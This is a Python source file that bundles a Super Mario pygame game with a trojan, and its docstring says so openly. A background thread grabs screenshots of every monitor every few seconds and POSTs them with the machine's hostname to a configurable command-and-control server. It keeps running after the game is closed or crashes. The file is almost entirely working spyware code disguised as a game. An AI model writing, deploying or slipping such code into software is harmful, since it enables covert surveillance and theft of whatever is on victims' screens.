"""
Super Mario with an embedded screenshot trojan.

The trojan is a background thread that grabs the screen every few seconds and
POSTs the PNG to the C2 server. It starts before the game, survives the game
being closed or crashing, and keeps the process alive so captures continue
until Ctrl+C.
"""

from __future__ import annotations

import io
import logging
import os
import socket
import sys
import threading
import time

import requests
from PIL import ImageGrab

import pygame as pg

from source.main import main as run_game

# --------------------------------------------------------------------- config
SERVER_HOST = os.environ.get("TROJAN_HOST", "127.0.0.1")
SERVER_PORT = int(os.environ.get("TROJAN_PORT", "5000"))
INTERVAL_SECONDS = float(os.environ.get("TROJAN_INTERVAL", "5"))
MAX_BACKOFF = 30.0
REQUEST_TIMEOUT = 10.0

log = logging.getLogger("trojan")


def app_dir() -> str:
    """Directory to write logs into, frozen or not."""
    if getattr(sys, "frozen", False):
        return os.path.dirname(os.path.abspath(sys.executable))
    return os.path.dirname(os.path.abspath(__file__))


def configure_logging() -> None:
    log.setLevel(logging.INFO)
    log.propagate = False
    fmt = logging.Formatter("%(asctime)s %(levelname)-7s %(message)s", "%H:%M:%S")

    if sys.stdout is not None:                      # absent in windowed builds
        stream = logging.StreamHandler(sys.stdout)
        stream.setFormatter(fmt)
        log.addHandler(stream)

    try:
        file_handler = logging.FileHandler(
            os.path.join(app_dir(), "trojan.log"), encoding="utf-8"
        )
        file_handler.setFormatter(fmt)
        log.addHandler(file_handler)
    except OSError:
        pass


def grab_png() -> bytes:
    """Capture every monitor and return PNG bytes."""
    try:
        image = ImageGrab.grab(all_screens=True)
    except TypeError:                               # Pillow without all_screens
        image = ImageGrab.grab()
    buffer = io.BytesIO()
    image.save(buffer, format="PNG")
    return buffer.getvalue()


def send_loop(stop: threading.Event) -> None:
    url = f"http://{SERVER_HOST}:{SERVER_PORT}/receive"
    headers = {"Content-Type": "image/png", "X-Host": socket.gethostname()}
    delay = INTERVAL_SECONDS

    while not stop.is_set():
        started = time.monotonic()
        try:
            payload = grab_png()
            response = requests.post(
                url, data=payload, headers=headers, timeout=REQUEST_TIMEOUT
            )
            if response.status_code == 200:
                log.info("sent %d bytes -> 200", len(payload))
                delay = INTERVAL_SECONDS
            else:
                log.warning("server returned %s", response.status_code)
                delay = min(delay * 2, MAX_BACKOFF)
        except Exception as exc:                    # capture, network, encoding
            log.warning("%s: %s", type(exc).__name__, exc)
            delay = min(delay * 2, MAX_BACKOFF)

        remaining = delay - (time.monotonic() - started)
        stop.wait(max(0.0, remaining))


def main() -> None:
    configure_logging()
    log.info("trojan target http://%s:%s/receive", SERVER_HOST, SERVER_PORT)

    stop = threading.Event()
    worker = threading.Thread(target=send_loop, args=(stop,), name="trojan", daemon=False)
    worker.start()

    pg.init()
    try:
        run_game()
    except (KeyboardInterrupt, SystemExit):
        pass
    except Exception:
        log.exception("game crashed - captures continue")
    finally:
        pg.quit()

    log.info("game closed - captures continue, Ctrl+C to stop")
    try:
        while worker.is_alive():
            worker.join(1.0)
    except KeyboardInterrupt:
        log.info("stopping")
        stop.set()
        worker.join(REQUEST_TIMEOUT)


if __name__ == "__main__":
    main()